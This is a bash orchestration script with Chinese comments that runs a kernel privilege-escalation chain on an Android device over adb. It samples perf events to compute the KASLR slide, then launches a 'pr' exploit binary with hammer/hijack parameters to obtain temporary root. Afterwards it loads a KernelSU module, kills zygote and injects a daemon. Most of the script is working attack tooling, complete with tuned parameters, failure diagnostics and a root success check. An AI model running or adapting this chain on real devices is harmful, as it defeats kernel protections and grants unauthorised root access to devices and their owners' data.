#!/usr/bin/env bash
# deploy/02-stage-a.sh —— 段 A：采样 → 求 KASLR slide → 打靶 → KSU → 装模块 → zygiskd → 等 daemon detach
#
# ★ injector 由本脚本（shell 域）启动，不由 post.sh 启动：
#   post.sh 跑在 KID（uid 0）里，它起的子进程会在 kill zygote 时被 cgroup 清理连带杀掉。
#   shell 域的进程不受影响（docs/07 实测）。
#
# 这一段跑完 framework 会软重启几次、adb 可能短暂掉线，属正常。
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

EXPECT_KERNEL="${EXPECT_KERNEL:-5.4.281-qgki-g00caa393cdd5}"
FORCE="${FORCE:-0}"
TIMEOUT_POST="${TIMEOUT_POST:-900}"

need_device

# ---------- 0. 前置检查 ----------
hr
say "前置检查"

krel=$(ash uname -r | tr -d '\r')
echo "kernel=$krel"
if [ "$krel" != "$EXPECT_KERNEL" ]; then
  die "内核不匹配（期望 $EXPECT_KERNEL）。ctrl.txt 的符号地址只对这个内核有效，换成别的内核等于瞎猜。"
fi

KSU_N=$(ash 'grep -c "^kernelsu " /proc/modules 2>/dev/null' | tr -d '\r')
if [ "${KSU_N:-0}" -gt 0 ] && [ "$FORCE" != "1" ]; then
  die "本 boot 已经打过靶（KSU 在 /proc/modules 里）。一次开机一枪：请先 adb reboot，或 FORCE=1 强制（不推荐）。"
fi

for n in perfips pr absmod kernelsu_prod.ko fixuts_dev.ko post.sh injector.sh vector_daemon_nomount.sh chk3.sh ctrl.txt; do
  sz=$(ash "stat -c %s $DEV_TMP/$n 2>/dev/null" | tr -d '\r')
  [ -n "$sz" ] || die "设备上缺 $DEV_TMP/$n —— 先跑 bash deploy/01-setup.sh"
done

echo "perf_event_paranoid=$(ash cat /proc/sys/kernel/perf_event_paranoid 2>/dev/null | tr -d '\r')"
echo "kptr_restrict=$(ash cat /proc/sys/kernel/kptr_restrict 2>/dev/null | tr -d '\r')"
echo "selinux=$(ash getenforce 2>/dev/null | tr -d '\r')"

mkdir -p "$WORK_DIR"

# ---------- 1. 采样 ----------
hr
say "[1/4] perfips 采样（15s 预热 + 173 轮，约 1–2 分钟）"
ash "rm -f $DEV_TMP/ips.txt; timeout 180 $DEV_TMP/perfips 15 173 > $DEV_TMP/ips.txt 2>/dev/null"
lines=$(ash "wc -l < $DEV_TMP/ips.txt" | tr -d '\r')
say "采样行数=${lines:-0}"
[ "${lines:-0}" -gt 1000 ] || die "采样太少（$DEV_TMP/ips.txt），perf_event_open 可能被拦"

say "拉到本地 $WORK_DIR/ips.txt"
a pull "$DEV_TMP/ips.txt" "$(winpath "$WORK_DIR/ips.txt")" >/dev/null || die "pull ips.txt 失败"

# ---------- 2. 求 slide ----------
hr
say "[2/4] 抽样 + 求 KASLR slide"
# 与 App 端一致：每 8 行取 1 行、最多 15000 样本
awk 'NR%8==0' "$WORK_DIR/ips.txt" | head -15000 > "$WORK_DIR/sample.txt"
PY=""
# 注意顺序：WindowsApps 里的 python3 是 Microsoft Store stub，会静默失败，所以真实 python 优先
for c in python python3 py; do
  if command -v "$c" >/dev/null 2>&1; then PY="$c"; break; fi
done
[ -n "$PY" ] || die "找不到 python（需要 python3）"

slide_rc=0
# 注意：python 是 Windows 原生程序，不认 MSYS 的 /d/... 路径，必须 winpath
# PYTHONIOENCODING：cmd 里 chcp 65001 之后 python 仍按 GBK 写中文会乱码，强制 UTF-8
slide_out=$(PYTHONIOENCODING=utf-8 "$PY" "$(winpath "$DEPLOY_DIR/slide.py")" "$(winpath "$WORK_DIR/sample.txt")" --ctrl "$(winpath "$ASSET_DIR/ctrl.txt")") || slide_rc=$?
printf '%s\n' "$slide_out" | sed 's/^/  /'
[ "$slide_rc" -eq 0 ] || die "求 slide 失败（NOSLIDE 就是证据不足，不要猜；换一次开机重来）"
SLIDE=$(printf '%s\n' "$slide_out" | awk '/^SLIDE /{print $2}')
[ -n "$SLIDE" ] || die "slide.py 没输出 SLIDE 行"
say "SLIDE = $SLIDE"

# ---------- 3. 打靶 ----------
hr
say "[3/4] 打靶（后台跑，随后轮询 post_prod2.out）"
say "  提示：打靶成功会触发 framework 软重启，adb 可能短暂掉线 30–60s，属正常"
# 保留 pr.log（跨 boot 的历史证据），只清本轮的 post 产物与 marker
ash "rm -f $DEV_TMP/post_prod2.out $DEV_TMP/inject_result.txt $DEV_TMP/post_started $DEV_TMP/tick.log; cp -f $DEV_TMP/pr.log $DEV_TMP/pr.log.prev 2>/dev/null; true"

PRCMD="nohup setsid $DEV_TMP/pr $SLIDE hammer hijack shape2 sen victim shell ph2=0 ncopy5 shots=25 maxr=8 nph=7 rounds=200 wcpu=6 mcpu=0 kids post=$DEV_TMP/post.sh > $DEV_TMP/pr.log 2>&1 < /dev/null &"
ash "$PRCMD"
say "已下发打靶命令"

# ---------- 4. 轮询 ----------
hr
say "[4/4] 等 POST-A DONE（最多 ${TIMEOUT_POST}s）"
waited=0
done_flag=0
while [ "$waited" -lt "$TIMEOUT_POST" ]; do
  sleep 5
  waited=$((waited+5))
  tail_out=$(ash "tail -6 $DEV_TMP/post_prod2.out 2>/dev/null" 2>/dev/null | tr -d '\r')
  if printf '%s' "$tail_out" | grep -q 'POST-A DONE'; then
    done_flag=1
    break
  fi
  # 快速失败：pr 已经退出、却始终没有 post_prod2.out ⇒ 打靶没拿到 root（post.sh 根本没被 exec）
  # 实测（2026-12-02 07:17 boot 8dd66e7e）：pr.log 里 CapEff=0000000000000000、[KID>out] NO，
  # 根因是"SLA 认不出自己的 task_struct ⇒ 不开火"。这类失败约占 1/3，本 boot 已用掉一枪，只能重启重来。
  if [ -z "$tail_out" ] && [ "$waited" -gt 20 ]; then
    prp=$(ash "pidof pr 2>/dev/null" | tr -d '\r')
    if [ -z "$prp" ]; then
      say "pr 已退出，但没有 $DEV_TMP/post_prod2.out ⇒ 打靶没拿到 root"
      ash "grep -E 'CapEff|KID>out|SLA|收工|DONE' $DEV_TMP/pr.log 2>/dev/null | tail -10" | tr -d '\r' | sed 's/^/  /'
      die "打靶失败（临时 root 未到手）。本 boot 已用掉一枪 —— adb reboot 后重跑。成功判据：pr.log 出现 uid=0(root)。"
    fi
  fi
  if [ $((waited % 30)) -eq 0 ]; then
    say "  t=${waited}s  $(printf '%s' "$tail_out" | tail -1)"
  fi
done

hr
say "post_prod2.out 尾部"
ash "tail -40 $DEV_TMP/post_prod2.out 2>/dev/null" | tr -d '\r' | sed 's/^/  /'
say "pr.log 尾部（打靶自身输出）"
ash "tail -15 $DEV_TMP/pr.log 2>/dev/null" | tr -d '\r' | sed 's/^/  /'

hr
if [ "$done_flag" -eq 1 ]; then
  say "段 A 完成（POST-A DONE）"
  if ash "grep -q 'READY_FOR_B=1' $DEV_TMP/post_prod2.out 2>/dev/null"; then
    say "READY_FOR_B=1 ⇒ zn-daemon 已 detach，可以 kill zygote 了"
  else
    say "⚠ 没看到 READY_FOR_B=1，仍尝试启动 injector（失败看 post_prod2.out 的 zn_daemon_ppid）"
  fi

  # ★ 关键：injector 必须由 shell 域（uid 2000）启动。
  # 它负责 kill zygote64，而 kill zygote 会触发 libprocessgroup 清理 uid 0 / uid 1000x 的 cgroup；
  # 只有 shell 的 cgroup 不受影响。旧版由 post.sh（KID, uid 0）启动的 injector 会被当场带走，
  # 实测 dmesg：libprocessgroup: Successfully killed process cgroup uid 0 pid 19446。
  say "启动 injector（shell 域，setsid 脱离）"
  ash "rm -f $DEV_TMP/injector.out; nohup setsid sh $DEV_TMP/injector.sh > $DEV_TMP/injector.out 2>&1 < /dev/null & echo started"
  sleep 3
  say "injector 进程数=$(ash "ps -A | grep -c '[i]njector.sh'" | tr -d '\r')"
  say "它会：kill zygote → 等 nsdaemon → 起 lspd → 等 specialize，全程约 1–2 分钟"
  say "下一步：bash deploy/03-stage-b.sh（它会自己等 inject_result.txt）"
else
  die "超时没等到 POST-A DONE；看上面 post_prod2.out / pr.log 尾部定位"
fi
